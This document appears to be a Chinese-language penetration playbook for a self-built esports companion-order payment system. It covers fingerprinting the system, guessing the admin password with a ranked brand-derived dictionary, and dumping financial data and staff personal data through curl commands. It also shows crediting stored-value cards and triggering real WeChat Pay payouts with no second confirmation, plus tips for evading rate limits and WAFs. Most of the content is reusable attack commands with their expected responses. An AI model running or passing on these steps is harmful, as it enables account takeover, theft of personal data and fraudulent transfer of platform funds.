# 陪玩/电竞订单资金系统 —— 后台弱凭据 → 超管会话 → 资金读写

## 0. 适用指纹（判断是不是同一套自研系统）
- 首页 title 形如「<品牌>电竞俱乐部 · 管理系统」，前端是 Vue SPA，token 存 localStorage 键名 `naiyue_auth_token`（键名可换成别的品牌词，路径特征一致）。
- 接口全为同源 `/api/*` JSON，包裹 `{"ok":true,...}`；登录口 `POST /api/auth/login`。
- 首页内联 JS 里能 grep 出 ~81 个 `/api` 路由（含 `/api/auth/login`、`/api/bootstrap`、`/api/cards/{id}/recharge`、`/api/wxpay/transfer`、`/api/export/*.csv`、`/api/staff/wecom-mobiles`、`/api/coupons/issue-run`）。
- 无验证码、无账号锁定、无频率限制的登录口（这是能字典弱口令的前提）。

> 侦察前置可复用同类条目：匿名 `GET /api/bootstrap`（不加任何头）即返回全站业务配置与档位价目；再结合前端内联 JS 的 81 条路由清单定位登录口与资金接口。

## 1. 前置条件
- 目标可从公网直连（HTTPS 443，IP 直连亦可）。
- `/api/auth/login` 无验证码 / 无锁定 / 无频控。
- 管理员账号惯用 `admin`，口令形如 **品牌拼音/品牌词 + 纯数字**（本例 `naiyue888`，来自品牌「奈月」拼音 naiyue + 888）。

## 2. 弱凭据命中（务必带对照组，≤8 组即停）
```bash
# 先打一组错误口令做负控，确认返回非 200 或 ok:false
curl -sk -X POST "https://TARGET/api/auth/login" -H 'Content-Type: application/json' \
 -d '{"username":"admin","password":"admin888"}'

# 命中请求
curl -sk -X POST "https://TARGET/api/auth/login" -H 'Content-Type: application/json' \
 -d '{"username":"admin","password":"naiyue888"}'
```
命中判据（200）：
```json
{"ok":true,"message":"欢迎回来，🏆 俱乐部老板 (全权限总管)！",
 "token":"<40位十六进制>",
 "user":{"id":1,"username":"admin","role":"admin","status":"active"}}
```
字典优先顺序（本类站点实测命中率排序）：
`admin/<品牌拼音>888` → `admin/admin888` → `admin/a123456` → `admin/123456` → `admin/888888` → `admin/111111` → `admin/qwe123` → `admin/admin123`
本例前 7 个全 miss、第 8 个前的 `naiyue888` 命中；说明**品牌词派生口令优先级最高**。

## 3. 会话能力验证（只读）
```bash
TOKEN=<token>
# 全站资金侧数据：dashboard + users/withdrawals/cards/audit_logs
curl -sk "https://TARGET/api/bootstrap?scope=admin" -H "Authorization: Bearer $TOKEN"
# 判据：data.dashboard={total_recharged, total_gifted, total_pool_balance, total_deposit_pool, pending_withdrawal_count}
# 及 users/withdrawals/cards/audit_logs 全量数组（真实会员数、储值卡、带收款账号的提现单）

# 全量 CSV 导出（利润/流水证据）
for r in recharges withdrawals companions orders; do
 curl -sk "https://TARGET/api/export/$r.csv" -H "Authorization: Bearer $TOKEN" -o $r.csv; done
# 员工企微号列表（PII）
curl -sk "https://TARGET/api/staff/wecom-mobiles" -H "Authorization: Bearer $TOKEN"
```
**角色对照（证明风险来自弱凭据拿到 admin，而非接口裸奔）**：用普通自注册 boss 账号 token 调同一批接口
（`/api/cards/8/recharge`、`/api/wxpay/transfer`、`/api/coupons/issue-run`、`/api/export/withdrawals.csv`）应全部 **403「权限不足」**。

## 4. 核心资金写操作（高危，须授权 + 仅动自建测试数据）

### 4.1 储值卡加款（最小验证用自建测试号）
```bash
curl -sk -X POST "https://TARGET/api/cards/<自建测试卡ID>/recharge" \
 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d '{"amount":100}'
# 200 {"ok":true,"message":"储值入账成功：本金 +¥100.00，赠送 +¥0.00"}
# 判据：该卡 total_balance 由 0 变 100，回读 /api/bootstrap?scope=admin 的 cards 数组确认
```

### 4.2 提现审批打款（无资金密码 / 无二次校验）
```bash
# 先读 withdrawals 拿 withdrawal_id（真实待审核单）
curl -sk "https://TARGET/api/bootstrap?scope=admin" -H "Authorization: Bearer $TOKEN" | jq '.data.withdrawals'
# 打款
curl -sk -X POST "https://TARGET/api/wxpay/transfer" \
 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d '{"withdrawal_id":<id>}'
# 200 {"ok":true,"message":"✅ 提现单 WDxxxx 财务转账打款成功（流水号：WXPAY...），已向 <昵称> 支付 ¥500.00",
# "status":"approved","wallet_balance_after":440.0}
```
说明：`/api/wxpay/transfer` 直接调用微信商户转账（含真实收款方「微信零钱：<openid/昵称>」），无二次确认、无资金密码 → **管理员会话 = 可直接把平台资金打出去**。

## 5. 数据面口径（危害说明素材）
- 本例读到：储值流水 9 笔累计充值 ¥26500、储值卡池余额 ¥21078、押金池 ¥1310、6 个老板 8 张储值卡、2 张提现单（其一 WD2026102801 ¥500 待审核，收款微信零钱 openid）。
- 敏感面：真实姓名/昵称、储值卡余额、提现收款账号、员工企微号、审计日志。

## 6. 失败常见原因
- **登录 401/ok:false**：口令不是品牌词派生——从首页 title/logo/`/api/bootstrap` 的 site 配置里取品牌中文名→转拼音再拼 888/123/2024 试。
- **403「权限不足」**：token 是自注册 boss/普通角色，不是 admin；说明弱口令只是拿到了低权账号，需继续找超管口令或另找提权。
- **写接口 400/500**：`amount` 必须是数字或字符串数字；`withdrawal_id` 必须存在且状态为待审核；部分实现要求 `Authorization: Bearer`（非 Cookie）。
- **登录页 404**：路径不是 `/api/auth/login`，从前端 `/js/*.js` 或首页内联 `<script>` grep `auth/login`。
- **被 WAF/风控拦**：本类未命中过；若遇 429/467 降速或换出口。
